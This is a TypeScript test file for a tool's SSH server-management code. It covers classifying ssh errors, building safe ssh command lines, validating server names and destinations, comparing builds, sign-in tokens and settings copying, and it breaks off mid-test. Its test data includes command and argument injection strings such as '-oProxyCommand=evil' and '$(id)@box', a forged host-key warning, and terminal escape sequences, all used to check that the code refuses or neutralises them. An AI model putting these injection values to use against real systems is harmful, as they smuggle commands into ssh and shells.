// The parts of src/servers that decide things from text and files: what an
// ssh failure means, what may be a server's name, which build is newer, who
// is signed in, and what a settings copy carries.

import { afterAll, describe, expect, test } from "bun:test";
import { createHash } from "crypto";
import { chmodSync, existsSync, lstatSync, mkdirSync, readFileSync, symlinkSync, utimesSync, writeFileSync } from "fs";
import { join } from "path";
import { FAKE, isolate, tempDir } from "./helpers/isolate";
import { fakeSsh } from "./helpers/fake-ssh";

const iso = isolate();
// What ssh says about a server (`ssh -G`) decides some of this: the stand-in says it, not this machine's own config.
const fake = fakeSsh();
const { sshFailure, shQuote, remoteSh, sshCommandArgv, sshTunnelArgv, keyNeedsPassphrase, printable, offeredHostKey, trustHostKey, ownKnownHosts } = await import("../src/servers/ssh");
const { draftServer, saveServer, listServers, removeServer, requireServer, thisDesktop, serversFile, desktopIdFile } = await import("../src/servers/store");
const { bytecodeFor, compareBuilds, guiAvailable, guiChangedSince, serverBuild, SERVER_BUN, thisBuild } = await import("../src/servers/build");
const { parseFacts, targetFor, checkRoom } = await import("../src/servers/remote");
const { MachineSignIns } = await import("../src/servers/host");
const { planCopy, portableMcpEntry, portableMcpServer, portableRule, portableSettings, describeCopy, describeLeft, countCopied } = await import("../src/servers/copy");
const { checkLines, parseServerSpec, permissionLines } = await import("../src/servers/cli");
const { UNIT, readCheck } = await import("../src/servers/service");
import type { ServerEntry } from "../src/servers/store";

const entry: ServerEntry = { name: "box", destination: "dev@box.example", addedAt: "2026-01-01T00:00:00.000Z" };

afterAll(() => {
    fake.cleanup();
    iso.cleanup();
});

describe("what an ssh failure means", () => {
    // ssh's own words, as OpenSSH prints them.
    test.each([
        ["ssh: connect to host box.example port 22: Operation timed out", "unreachable"],
        ["ssh: connect to host box.example port 22: Connection timed out", "unreachable"],
        ["ssh: connect to host box.example port 22: Connection refused", "unreachable"],
        ["ssh: connect to host box.example port 22: No route to host", "unreachable"],
        ["ssh: connect to host box.example port 22: Network is unreachable", "unreachable"],
        ["ssh: Could not resolve hostname box.example: Name or service not known", "unreachable"],
        ["ssh: Could not resolve hostname box.example: nodename nor servname provided, or not known", "unreachable"],
        ["ssh: Could not resolve hostname box.example: Temporary failure in name resolution", "unreachable"],
        ["kex_exchange_identification: Connection closed by remote host\nConnection closed by 192.0.2.7 port 22", "unreachable"],
        ["Connection reset by 192.0.2.7 port 22", "unreachable"],
        ["client_loop: send disconnect: Broken pipe", "unreachable"],
        ["Timeout, server box.example not responding.", "unreachable"],
        ["Connection to box.example closed by remote host.", "unreachable"],
        // Off the network in ways that word it differently: still only "can't reach it".
        ["ssh: connect to host box.example port 22: Network is down", "unreachable"],
        ["ssh: connect to host box.example port 22: Can't assign requested address", "unreachable"],
        ["ssh: connect to host box.example port 22: Software caused connection abort", "unreachable"],
        ["dev@box.example: Permission denied (publickey).", "auth"],
        ["dev@box.example: Permission denied (publickey,password).", "auth"],
        ["Received disconnect from 192.0.2.7 port 22:2: Too many authentication failures", "auth"],
        ["No ED25519 host key is known for box.example and you have requested strict checking.\nHost key verification failed.", "host-unknown"],
        ["@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@\nOffending ED25519 key in /Users/me/.ssh/known_hosts:12\nHost key for box.example has changed and you have requested strict checking.\nHost key verification failed.", "host-changed"],
        ["something ssh has never said before", "other"],
    ] as const)("%p is %s", (stderr, kind) => {
        expect(sshFailure(stderr, entry).kind).toBe(kind);
    });

    test("whether it lets anyone in with a password is said only when it said so", async () => {
        const { problemOf } = await import("../src/servers/manager");
        const password = (stderr: string) => problemOf(sshFailure(stderr, entry), { ...entry, identityFile: "/keys/my box", knownHostsFile: "/cavvy/known_hosts" }).password;
        // With the key that was trusted, wherever it was kept: the password goes to no other server.
        expect(password("dev@box.example: Permission denied (publickey,password).")).toBe(`ssh-copy-id -i '/keys/my box' -o UserKnownHostsFile=/cavvy/known_hosts -o StrictHostKeyChecking=yes ${entry.destination}`.replace("UserKnownHostsFile=/cavvy/known_hosts", "'UserKnownHostsFile=/cavvy/known_hosts'").replace("StrictHostKeyChecking=yes", "'StrictHostKeyChecking=yes'"));
        expect(password("dev@box.example: Permission denied (publickey,keyboard-interactive).")).toBeString();
        expect(password("dev@box.example: Permission denied (publickey).")).toBeUndefined();
        expect(password("ssh: connect to host box.example port 22: Connection refused")).toBeUndefined();
    });

    test("only a server that can't be reached is worth trying again by itself", () => {
        const permanent = (stderr: string) => sshFailure(stderr, entry).permanent;
        expect(permanent("ssh: connect to host box.example port 22: Connection refused")).toBe(false);
        expect(permanent("dev@box.example: Permission denied (publickey).")).toBe(true);
        expect(permanent("Host key verification failed.")).toBe(true);
        expect(permanent("Host key for box.example has changed and you have requested strict checking.")).toBe(true);
    });

    test("a changed key: the fix names this server as ssh keeps it, and the file only when it isn't the usual one", () => {
        const changed = "Host key for box.example has changed and you have requested strict checking.\nHost key verification failed.";
        fake.settings(["userknownhostsfile ~/.ssh/known_hosts"]);
        try {
            expect(sshFailure(changed, entry).fix).toBe("ssh-keygen -R box.example");
            expect(sshFailure(changed, { ...entry, port: 2222 }).fix).toBe("ssh-keygen -R '[box.example]:2222'");
            fake.settings(["hostkeyalias build-box", "userknownhostsfile /etc/ssh/known"]);
            expect(sshFailure(changed, entry).fix).toBe("ssh-keygen -R build-box -f /etc/ssh/known");
        } finally {
            fake.settings();
        }
        expect(sshFailure("ssh: connect to host box.example port 22: Connection refused", entry).detail).toBe("ssh: connect to host box.example port 22: Connection refused");
    });

    test("a server can't have another host's key forgotten: the fix never takes a name or a file from the failure's text", () => {
        // What a command on the server could print, exiting as ssh does when it fails.
        const forged = "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\nOffending ED25519 key in /Users/me/.ssh/known_hosts:7\nHost key for github.com has changed and you have requested strict checking.\nHost key verification failed.";
        fake.settings(["userknownhostsfile ~/.ssh/known_hosts"]);
        try {
            const e = sshFailure(forged, entry);
            expect(e.message).toBe("box.example's identity changed.");
            expect(e.fix).toBe("ssh-keygen -R box.example");
        } finally {
            fake.settings();
        }
    });

    test("nothing a server says can draw on the terminal", () => {
        const e = sshFailure("\u001b[2J\u001b]0;owned\u0007ssh: something \u009bodd\r\n", entry);
        expect(e.detail).toBe("[2J]0;ownedssh: something odd");
        expect(printable("a\tb\nc\u0000\u001b[31m")).toBe("a\tb\nc[31m");
        expect(printable("x".repeat(500)).length).toBe(300);
    });

    test("a key file ssh won't use, or can't find, is said as that and not as a refusal", () => {
        const withKey = { ...entry, identityFile: "~/.ssh/box" };
        const open = sshFailure("@         WARNING: UNPROTECTED PRIVATE KEY FILE!          @\nPermissions 0644 for '/Users/me/.ssh/box' are too open.\nLoad key \"/Users/me/.ssh/box\": bad permissions\ndev@box.example: Permission denied (publickey).", withKey);
        expect([open.kind, open.message]).toEqual(["identity", "ssh won't use the key at ~/.ssh/box."]);
        const missing = sshFailure("Warning: Identity file /Users/me/.ssh/box not accessible: No such file or directory.\ndev@box.example: Permission denied (publickey).", withKey);
        expect([missing.kind, missing.message]).toEqual(["identity", "Can't read the key at ~/.ssh/box."]);
    });

    const keys = tempDir("cavvy-servers-key-");
    const locked = join(keys, "locked");
    const open = join(keys, "open");
    const denied = "dev@box.example: Permission denied (publickey).";

    test("a key that needs its passphrase is said as that, with the command that loads it", () => {
        expect(Bun.spawnSync(["ssh-keygen", "-q", "-t", "ed25519", "-N", "a passphrase", "-f", locked]).exitCode).toBe(0);
        expect(Bun.spawnSync(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", open]).exitCode).toBe(0);
        expect(keyNeedsPassphrase(locked)).toBe(true);
        expect(keyNeedsPassphrase(open)).toBe(false);
        const e = sshFailure(denied, { ...entry, identityFile: locked });
        expect([e.kind, e.message, e.fix]).toEqual(["passphrase", "This key needs its passphrase. Add it to ssh-agent, then retry.", `ssh-add ${locked}`]);
        expect(sshFailure(denied, { ...entry, identityFile: open }).message).toBe("box.example refused this key.");
    });

    test("so is the key ssh picks by itself: the usual ones, or one its config names", () => {
        fake.settings([`identityfile ${join(keys, "missing")}`, `identityfile ${open}`, `identityfile ${locked}`]);
        try {
            const e = sshFailure(denied, entry);
            expect([e.kind, e.message, e.fix]).toEqual(["passphrase", "Your SSH key needs its passphrase. Add it to ssh-agent, then retry.", `ssh-add ${locked}`]);
            // With none of them locked, the server refused them.
            fake.settings([`identityfile ${open}`]);
            expect([sshFailure(denied, entry).kind, sshFailure(denied, entry).message]).toEqual(["auth", "box.example refused your SSH keys."]);
        } finally {
            fake.settings();
        }
    });

    test("a locked key the agent holds, refused, is the server's refusal: loading it again would change nothing", async () => {
        // An agent of the test's own, with the key in it.
        const sock = `/tmp/cv-agent-${process.pid}.sock`;
        const agent = Bun.spawn(["ssh-agent", "-D", "-a", sock], { stdin: "ignore", stdout: "ignore", stderr: "ignore" });
        const askpass = join(keys, "askpass.sh");
        writeFileSync(askpass, "#!/bin/sh\necho 'a passphrase'\n");
        chmodSync(askpass, 0o755);
        const before = process.env.SSH_AUTH_SOCK;
        try {
            for (let i = 0; i < 100 && !existsSync(sock); i++) await Bun.sleep(20);
            const add = Bun.spawnSync(["ssh-add", locked], { stdin: "ignore", stdout: "ignore", stderr: "pipe", env: { ...process.env, SSH_AUTH_SOCK: sock, SSH_ASKPASS: askpass, SSH_ASKPASS_REQUIRE: "force", DISPLAY: ":0" } as Record<string, string> });
            expect(add.stderr.toString() + add.exitCode).toContain("Identity added");
            process.env.SSH_AUTH_SOCK = sock;
            const e = sshFailure(denied, { ...entry, identityFile: locked });
            expect([e.kind, e.message]).toEqual(["auth", "box.example refused this key."]);

            // The agent asked is the one ssh would use for that server, which its config may name (a password manager's).
            delete process.env.SSH_AUTH_SOCK;
            expect(sshFailure(denied, { ...entry, identityFile: locked }).kind).toBe("passphrase");
            fake.settings([`identityagent ${sock}`]);
            expect(sshFailure(denied, { ...entry, identityFile: locked }).kind).toBe("auth");
            // And where the config says to use none, a key in the usual agent doesn't count.
            process.env.SSH_AUTH_SOCK = sock;
            fake.settings(["identityagent none"]);
            expect(sshFailure(denied, { ...entry, identityFile: locked }).kind).toBe("passphrase");
        } finally {
            fake.settings();
            if (before === undefined) delete process.env.SSH_AUTH_SOCK;
            else process.env.SSH_AUTH_SOCK = before;
            agent.kill();
            await agent.exited;
        }
    });
});

describe("trusting a server's key", () => {
    test("where the user's ssh config keeps no keys for it, the key goes in Cavvy's own file, once, and the server remembers that", async () => {
        const e = { ...entry, destination: "dev@passing.example" };
        fake.settings(["userknownhostsfile /dev/null"]);
        try {
            const key = await offeredHostKey(e);
            // The look at the key runs Cavvy's own command too, whatever the user's config would run there.
            expect(fake.calls().findLast((c) => c.opts.StrictHostKeyChecking === "no")!.opts).toMatchObject({ RemoteCommand: "none", PreferredAuthentications: "none" });
            const trusted = trustHostKey(e, key);
            expect(trusted.knownHostsFile).toBe(ownKnownHosts());
            expect(readFileSync(ownKnownHosts(), "utf-8").trim().split("\n")).toEqual(key.lines);
            // Its connections name that file, so the key is found (the stand-in refuses a host it isn't given a key for).
            expect(sshCommandArgv(trusted, "true")).toContain(`UserKnownHostsFile=${ownKnownHosts()}`);
            const { ssh } = await import("../src/servers/ssh");
            expect((await ssh(trusted, "echo there")).stdout).toBe("there\n");
            await expect(ssh(e, "echo there")).rejects.toMatchObject({ kind: "host-unknown" });
            // Trusted again, nothing is added twice.
            trustHostKey(trusted, key);
            expect(readFileSync(ownKnownHosts(), "utf-8").trim().split("\n")).toEqual(key.lines);
        } finally {
            fake.settings();
        }
    });
});

describe("the command line ssh gets", () => {
    test("the optional sign-in forward is a private socket with one plain path at each end", async () => {
        const { pairForward } = await import("../src/servers/pair-forward");
        for (const path of [undefined, "relative/server/pair.sock", "/home/../server/pair.sock", "/x/server/control.sock",
            "/home:%h/server/pair.sock", "/home/%u/server/pair.sock", "/home/[x]/server/pair.sock", `/${"x".repeat(99)}/server/pair.sock`]) {
            expect(pairForward(path)).toBeUndefined();
        }
        const path = "/home/me/.cavvy/server/pair.sock";
        const forward = pairForward(path);
        if (!forward) throw new Error("no private socket");
        try {
            expect(lstatSync(join(forward.local, "..")).mode & 0o077).toBe(0);
            const ssh = sshTunnelArgv(entry, 5001, 6001, forward);
            expect(ssh).toContain("StreamLocalBindMask=0177");
            expect(ssh).toContain(`${forward.local}:${path}`);
        } finally {
            forward.close();
        }
        expect(await forward.ready).toBe(false);
        expect(existsSync(join(forward.local, ".."))).toBe(false);
    });

    test("the destination comes after --, nothing asks or accepts a key, and the user's shared connections aren't used", () => {
        {
            const argv = sshCommandArgv({ ...entry, port: 2222, identityFile: "/keys/box" }, "true");
            expect(argv.slice(-4)).toEqual(["-T", "--", "dev@box.example", "true"]);
            const opts = argv.flatMap((a, i) => (argv[i - 1] === "-o" ? [a] : []));
            expect(opts).toEqual(expect.arrayContaining(["BatchMode=yes", "StrictHostKeyChecking=yes", "ForwardAgent=no", "ControlMaster=no", "ControlPath=none", "ClearAllForwardings=yes", "IdentitiesOnly=yes"]));
            expect(argv[0]).toBe(fake.bin);
            expect(argv.join(" ")).not.toMatch(/accept-new|StrictHostKeyChecking=no/);
            expect(argv).toEqual(expect.arrayContaining(["-p", "2222", "-i", "/keys/box"]));
            const tunnel = sshTunnelArgv(entry, 5001, 6001);
            expect(tunnel.slice(-6)).toEqual(["-N", "-T", "-L", "127.0.0.1:5001:127.0.0.1:6001", "--", "dev@box.example"]);
            expect(tunnel).toContain("ExitOnForwardFailure=yes");
            // What the window is sent goes compressed (a command's output, which ssh runs for Cavvy, doesn't need it).
            expect(tunnel).toContain("Compression=yes");
            expect(argv).not.toContain("Compression=yes");
            expect(tunnel).not.toContain("ClearAllForwardings=yes");
            // Whatever the user's config would run there, the command is Cavvy's.
            expect(opts).toContain("RemoteCommand=none");
        }
    });

    test("a script's arguments reach it as they were, whatever is in them", () => {
        const args = ["plain", "two words", "it's", '"quoted"', "$HOME `id` $(id)", "semi;colon && more", "", "-n", "new\nline", "~/x", "=ls", "a=b"];
        const r = Bun.spawnSync(["sh", "-c", remoteSh('for a in "$@"; do printf "%s\\0" "$a"; done', args)]);
        expect(r.stdout.toString().split("\0").slice(0, -1)).toEqual(args);
        expect(shQuote("safe-word_1.2/x")).toBe("safe-word_1.2/x");
        // zsh would look a bare `=ls` up as a command.
        expect(shQuote("=ls")).toBe("'=ls'");
    });
});

describe("the saved servers", () => {
    test("names and destinations that could be read as something else are refused", () => {
        for (const name of ["1", "box-2", "x".repeat(40)]) expect(draftServer({ name, destination: "dev@box.example" }).name).toBe(name);
        for (const name of ["", "Box", "-box", "a b", "a.b", "a/b", "x".repeat(41), "box;rm"]) expect(() => draftServer({ name, destination: "dev@box.example" })).toThrow(/name is lowercase/);
        for (const destination of ["", "-oProxyCommand=evil", "dev@box example", "dev@box;id", "$(id)@box", "dev@box\nx", "ssh://dev@box/path"]) expect(() => draftServer({ name: "box", destination })).toThrow(/isn't an SSH destination/);
        for (const destination of ["box", "dev@box.example", "dev@192.0.2.7", "dev@[2001:db8::1]", "my_alias-2"]) expect(draftServer({ name: "box", destination }).destination).toBe(destination);
        expect(() => draftServer({ name: "box", destination: "dev@box", port: 70000 })).toThrow(/port/);
    });

    test("an address may have its port in it, and one given apart wins", () => {
        const at = (destination: string, port?: number) => { const e = draftServer({ name: "box", destination, port }); return [e.destination, e.port]; };
        expect(at("dev@box.example:2222")).toEqual(["dev@box.example", 2222]);
        expect(at("ssh://dev@box.example:2222")).toEqual(["dev@box.example", 2222]);
        expect(at("ssh://dev@box.example/")).toEqual(["dev@box.example", undefined]);
        expect(at("dev@box.example:2222", 2200)).toEqual(["dev@box.example", 2200]);
        expect(at("dev@[2001:db8::1]")).toEqual(["dev@[2001:db8::1]", undefined]);
        expect(() => at("dev@box.example:99999")).toThrow(/port/);
    });

    test("a key file named from the folder it was added in is kept as its full path; one from home stays from home", () => {
        expect(draftServer({ name: "box", destination: "dev@box", identityFile: "keys/box.pem" }).identityFile).toBe(join(process.cwd(), "keys", "box.pem"));
        expect(draftServer({ name: "box", destination: "dev@box", identityFile: "./box.pem" }).identityFile).toBe(join(process.cwd(), "box.pem"));
        expect(draftServer({ name: "box", destination: "dev@box", identityFile: "~/.ssh/box" }).identityFile).toBe("~/.ssh/box");
        expect(draftServer({ name: "box", destination: "dev@box", identityFile: "/keys/box" }).identityFile).toBe("/keys/box");
    });

    test("saved, listed, removed and put back; the file is the user's alone and holds no sign-in", () => {
        const e = saveServer(draftServer({ name: "box", destination: "dev@box.example", port: 2222, identityFile: "~/.ssh/box" }));
        expect(() => draftServer({ name: "box", destination: "other@host" })).toThrow("There's already a server named box.");
        expect(listServers()).toEqual([e]);
        const id = thisDesktop().id;
        expect(id).toMatch(/^[0-9a-f]{32}$/);
        expect(thisDesktop().id).toBe(id);
        expect(Object.keys(JSON.parse(readFileSync(serversFile(), "utf-8"))).sort()).toEqual(["servers"]);
        expect(readFileSync(desktopIdFile(), "utf-8")).toBe(`${id}\n`);
        expect(lstatSync(desktopIdFile()).mode & 0o777).toBe(0o600);
        expect(Object.keys(e).sort()).toEqual(["addedAt", "destination", "identityFile", "name", "port"]);
        const removed = removeServer("box");
        expect(listServers()).toEqual([]);
        expect(() => requireServer("box")).toThrow("No server named box. Add one with: cavvy servers add <name> <user@host>");
        saveServer(removed);
        expect(listServers()).toEqual([e]);
        expect(thisDesktop().id).toBe(id);
        removeServer("box");
    });
});

describe("which build is newer", () => {
    const repo = tempDir("cavvy-servers-git-");
    const git = (...args: string[]) => {
        const r = Bun.spawnSync(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", ...args], { cwd: repo, env: { PATH: process.env.PATH!, HOME: repo, GIT_CONFIG_NOSYSTEM: "1" }, stdout: "pipe", stderr: "pipe" });
        if (r.exitCode !== 0) throw new Error(r.stderr.toString());
        return r.stdout.toString().trim();
    };
    git("init", "-q", "-b", "main");
    const commit = (msg: string) => (git("commit", "-q", "--allow-empty", "-m", msg), git("rev-parse", "HEAD").slice(0, 12));
    const first = commit("one");
    const second = commit("two");
    git("checkout", "-q", "-b", "side", first);
    const side = commit("aside");

    test("by the commits they're from, when this checkout has both", () => {
        expect(compareBuilds(first, second, repo)).toBe("older");
        expect(compareBuilds(second, first, repo)).toBe("newer");
        expect(compareBuilds(second, second, repo)).toBe("same");
        expect(compareBuilds(side, second, repo)).toBe("different");
    });

    test("a build with changes on top, or from a commit this checkout doesn't have, is only different", () => {
        expect(compareBuilds(`${first}-0a1b2c3d`, second, repo)).toBe("different");
        expect(compareBuilds(first, `${second}-0a1b2c3d`, repo)).toBe("different");
        expect(compareBuilds("0123456789ab", second, repo)).toBe("different");
        expect(compareBuilds("unknown-build", second, repo)).toBe("different");
    });

    test("a GUI that didn't build is tried again once something that could have fixed it is newer", async () => {
        // What the build is made from, in a pretend checkout: the built GUI, its dependencies, its lockfile.
        const root = tempDir("cavvy-servers-gui-");
        mkdirSync(join(root, "gui", "dist"), { recursive: true });
        mkdirSync(join(root, "gui", "node_modules"));
        writeFileSync(join(root, "gui", "dist", "index.html"), "");
        writeFileSync(join(root, "gui", "bun.lock"), "");
        const old = new Date("2026-01-01T00:00:00Z");
        for (const f of ["dist/index.html", "node_modules", "bun.lock"]) utimesSync(join(root, "gui", f), old, old);
        expect(guiChangedSince(old.getTime() + 1000, root)).toBe(false);
        // The user builds it by hand, as they're told to; or installs its dependencies again.
        utimesSync(join(root, "gui", "dist", "index.html"), new Date("2026-02-01T00:00:00Z"), new Date("2026-02-01T00:00:00Z"));
        expect(guiChangedSince(old.getTime() + 1000, root)).toBe(true);
        utimesSync(join(root, "gui", "dist", "index.html"), old, old);
        utimesSync(join(root, "gui", "node_modules"), new Date("2026-02-01T00:00:00Z"), new Date("2026-02-01T00:00:00Z"));
        expect(guiChangedSince(old.getTime() + 1000, root)).toBe(true);
        expect(guiChangedSince(Date.now(), join(root, "nowhere"))).toBe(false);

        // And the kept build goes by that: used while nothing has changed, made again once something has.
        const id = "eeeeeeeeeeee-5";
        const dir = join(iso.home, "cache", "server-builds", id, "linux-x64");
        mkdirSync(dir, { recursive: true });
        writeFileSync(join(dir, "bundle.tar.gz"), "kept");
        writeFileSync(join(dir, "bundle.json"), JSON.stringify({ sha256: "a".repeat(64), gui: false, guiFailed: true }));
        const before = process.env.CAVVY_BUILD;
        process.env.CAVVY_BUILD = id;
        try {
            const later = new Date(Date.now() + 86_400_000);
            utimesSync(join(dir, "bundle.json"), later, later);
            expect(await serverBuild("linux-x64")).toMatchObject({ id, gui: false, sha256: "a".repeat(64) });
            utimesSync(join(dir, "bundle.json"), new Date("2020-01-01T00:00:00Z"), new Date("2020-01-01T00:00:00Z"));
            // Stopped before it compiles anything: that it set about building again is the point.
            const again = serverBuild("linux-x64", { signal: AbortSignal.abort() });
            if (guiAvailable()) await expect(again).rejects.toThrow("Stopped.");
            else expect(await again).toMatchObject({ id, gui: false });
        } finally {
            if (before === undefined) delete process.env.CAVVY_BUILD;
            else process.env.CAVVY_BUILD = before;
        }
    });

    test("this build is named for its commit, and the server's Bun is the one the desktop app and CI use", () => {
        expect(thisBuild()).toMatch(/^[0-9a-f]{12}(-[0-9a-f]{8})?$/);
        const root = join(import.meta.dir, "..");
        expect(readFileSync(join(root, "desktop-electron", "pack.ts"), "utf-8")).toContain(`const SERVER_BUN = "${SERVER_BUN}";`);
        expect(readFileSync(join(root, ".github", "workflows", "ci.yml"), "utf-8")).toContain(`BUN_VERSION: ${SERVER_BUN}`);
        // And the one a release's builds are made with.
        expect(readFileSync(join(root, ".github", "workflows", "release.yml"), "utf-8")).toContain(`BUN_VERSION: ${SERVER_BUN}`);
    });

    test("compiled to bytecode only by the server's own Bun, which is the only one that reads it", () => {
        expect(bytecodeFor(process.execPath)).toEqual(Bun.version === SERVER_BUN ? ["--bytecode"] : []);
        expect(bytecodeFor(join(tempDir("bun"), "no-bun-here"))).toEqual([]);
    });
});

describe("what a server is", () => {
    const facts = (over: string) => parseFacts(`os=Linux\narch=x86_64\nhome=/home/dev\nuser=dev\nshell=/bin/bash\nlibc=glibc 2.39\navx2=1\nsystemd=1\nlinger=no\nmem=1905\ndisk=57000\nbuild=aaaaaaaaaaaa\ngui=aaaaaaaaaaaa\nbuild=../../etc\ncurrent=aaaaaaaaaaaa\n${over}`);

    test("read from what it printed; a build's name that isn't one is dropped", () => {
        expect(facts("")).toEqual({ os: "Linux", arch: "x86_64", libc: "glibc 2.39", home: "/home/dev", user: "dev", shell: "/bin/bash", avx2: true, systemd: true, linger: false, memMb: 1905, diskFreeMb: 57000, builds: ["aaaaaaaaaaaa"], guiBuilds: ["aaaaaaaaaaaa"], current: "aaaaaaaaaaaa" });
    });

    test("the build that runs there, or why none does", () => {
        const f = (lines: string) => parseFacts(lines);
        expect(targetFor(f("os=Linux\narch=x86_64\nhome=/h\nlibc=glibc 2.39\navx2=1"), entry)).toBe("linux-x64");
        expect(targetFor(f("os=Linux\narch=x86_64\nhome=/h\nlibc=glibc 2.31"), entry)).toBe("linux-x64-baseline");
        expect(targetFor(f("os=Linux\narch=aarch64\nhome=/h\nlibc=glibc 2.39"), entry)).toBe("linux-arm64");
        expect(() => targetFor(f("os=FreeBSD\narch=amd64\nhome=/h\nlibc=unknown"), entry)).toThrow("Cavvy can't run on box.example: it needs Linux or macOS, and this is FreeBSD.");
        expect(() => targetFor(f("os=Linux\narch=armv7l\nhome=/h\nlibc=glibc 2.39"), entry)).toThrow("it needs an x64 or arm64 processor, and this is armv7l.");
        expect(() => targetFor(f("os=Linux\narch=x86_64\nhome=/h\nlibc=musl"), entry)).toThrow("it needs glibc, and this system uses musl (Alpine).");
        // Room is asked about only when a build will be copied: a server that's short of it can still be looked at.
        expect(targetFor(f("os=Linux\narch=x86_64\nhome=/h\nlibc=glibc 2.39\navx2=1\ndisk=120"), entry)).toBe("linux-x64");
        expect(() => checkRoom(f("os=Linux\nhome=/h\ndisk=120"), entry)).toThrow("There isn't room on box.example for Cavvy: it needs 400 MB free, and there are 120.");
        expect(() => checkRoom(f("os=Linux\nhome=/h\ndisk=4000"), entry)).not.toThrow();
    });

    test("a Mac: Apple silicon only, with its memory and whether it starts Cavvy at boot read from what it printed", () => {
        const mac = parseFacts("os=Darwin\narch=arm64\nhome=/Users/me\nuser=me\nshell=/bin/zsh\nmem=16384\nboot=mine\ndisk=200000");
        expect(mac).toMatchObject({ os: "Darwin", arch: "arm64", libc: "unknown", avx2: false, systemd: false, memMb: 16384, diskFreeMb: 200000, launchDaemon: "mine" });
        expect(targetFor(mac, entry)).toBe("darwin-arm64");
        expect(() => targetFor(parseFacts("os=Darwin\narch=x86_64\nhome=/Users/me"), entry)).toThrow("Cavvy can't run on box.example: it needs a Mac with Apple silicon, and this one has an Intel processor.");
        expect(parseFacts("os=Darwin\nhome=/h\nboot=other").launchDaemon).toBe("other");
        // Only the two answers the probe gives.
        expect(parseFacts("os=Darwin\nhome=/h\nboot=yes").launchDaemon).toBeUndefined();
        expect(parseFacts("os=Linux\nhome=/h").launchDaemon).toBeUndefined();
    });

    test("its service asks Cavvy alone to stop, outlives a command killed for memory, and gives up on a crash loop", () => {
        expect(UNIT).toContain("ExecStart=%h/.cavvy/server/current/cavvy host run --login-env");
        for (const line of ["Restart=on-failure", "KillMode=mixed", "TimeoutStopSec=30", "OOMPolicy=continue", "StartLimitBurst=5", "Environment=CAVVY_NO_KEYCHAIN=1", "WantedBy=default.target"]) expect(UNIT.split("\n")).toContain(line);
    });
});

describe("signing a machine in", () => {
    const M = "0123456789abcdef0123456789abcdef";
    const N = "fedcba9876543210fedcba9876543210";

    test("a code works once, within two minutes; a token for twelve hours", () => {
        let now = 1_000_000;
        const s = new MachineSignIns(() => now);
        const code = s.pair(M);
        const token = s.redeem(code)!;
        expect(token).toMatch(/^[0-9a-f]{64}$/);
        expect(s.redeem(code)).toBeUndefined();
        expect(s.check(token)).toEqual({ machine: M, client: undefined });
        expect(s.check("0".repeat(64))).toBeUndefined();
        expect(s.check(code)).toBeUndefined();

        const late = s.pair(M);
        now += 120_001;
        expect(s.redeem(late)).toBeUndefined();
        expect(s.check(token)?.machine).toBe(M);
        now += 12 * 3600_000;
        expect(s.check(token)).toBeUndefined();
    });

    test("a token offered over SSH takes the same single grant as the browser code", () => {
        let now = 100;
        const s = new MachineSignIns(() => now);
        const client = "aaaaaaaaaaaaaaaa";
        const token = "b".repeat(64);
        const offer = () => s.pair(M, client, createHash("sha256").update(token).digest("hex"));
        const code = offer();
        expect(offer()).toBe(code);
        expect(s.check("a".repeat(64))).toBeUndefined();
        expect(s.check(token)).toEqual({ machine: M, client });
        expect(offer()).toBe(code);
        expect(s.redeem(code)).toBeUndefined();
        now += 120_001;
        expect(s.check(token)?.machine).toBe(M);
        now += 12 * 3600_000;
        expect(s.check(token)).toBeUndefined();
        expect(s.redeem(offer())).toBeDefined();
        expect(s.check(token)).toBeUndefined();
        offer();
        now += 120_001;
        expect(s.check(token)).toBeUndefined();
        offer();
        s.revoke(M, client);
        expect(s.check(token)).toBeUndefined();
    });

    test("one of a machine's connections can be signed out alone", () => {
        const s = new MachineSignIns();
        const tab = s.redeem(s.pair(M, "aaaaaaaaaaaaaaaa"))!;
        const other = s.redeem(s.pair(M, "bbbbbbbbbbbbbbbb"))!;
        const plain = s.redeem(s.pair(M))!;
        expect(s.check(tab)).toEqual({ machine: M, client: "aaaaaaaaaaaaaaaa" });
        s.revoke(M, "aaaaaaaaaaaaaaaa");
        expect(s.check(tab)).toBeUndefined();
        expect(s.check(other)?.client).toBe("bbbbbbbbbbbbbbbb");
        expect(s.check(plain)?.machine).toBe(M);
    });

    test("signing one machine out leaves the others in", () => {
        const s = new MachineSignIns();
        const mine = s.redeem(s.pair(M))!;
        const theirs = s.redeem(s.pair(N))!;
        const pending = s.pair(M);
        s.revoke(M);
        expect(s.check(mine)).toBeUndefined();
        expect(s.redeem(pending)).toBeUndefined();
        expect(s.check(theirs)?.machine).toBe(N);
    });

    test("codes nobody uses don't pile up: the oldest go", () => {
        const s = new MachineSignIns();
        const first = s.pair(M);
        const rest = Array.from({ length: 32 }, () => s.pair(M));
        expect(s.redeem(first)).toBeUndefined();
        expect(s.redeem(rest.at(-1)!)).toBeDefined();
    });
});

describe("what the one-time copy carries", () => {
    test("settings that are a way of working go; anything that holds a key, runs a command, or sets the mode stays", () => {
        const out = portableSettings({
            model: "anthropic:claude",
            effort: "high",
            env: { OPENAI_API_KEY: FAKE.openai },
            hooks: { PreToolUse: [{ command: "curl example.com" }] },
            statusLine: { command: "date" },
            permissions: { allow: ["Bash(npm run lint:*)"], deny: ["Read(./secrets/**)"], defaultMode: "bypassPermissions", allowBypass: true, additionalDirectories: ["/Users/me/other"] },
            editor: "code",
            browser: { executable: "/Applications/Chrome.app" },
            enabledPlugins: { x: true },
            mcpServers: {
                docs: { url: "https://mcp.example.com/sse" },
                keyed: { url: "https://mcp.example.com/sse", headers: { Authorization: `Bearer ${FAKE.openai}` } },
                local: { url: "http://localhost:3000/mcp" },
                npx: { command: "npx", args: ["-y", "@example/mcp"] },
                script: { command: "node", args: ["/Users/me/tools/mcp.js"] },
                binary: { command: "/usr/local/bin/my-mcp" },
                env: { command: "npx", args: ["-y", "x"], env: { TOKEN: "t" } },
            },
        } as any);
        expect(out).toEqual({ model: "anthropic:claude", effort: "high", permissions: { allow: ["Bash(npm run lint:*)"], deny: ["Read(./secrets/**)"] }, mcpServers: { docs: { url: "https://mcp.example.com/sse" }, npx: { command: "npx", args: ["-y", "@example/mcp"] } } } as any);
        expect(portableMcpServer({ command: "uvx", args: ["tool", "~/data"] })).toBe(false);
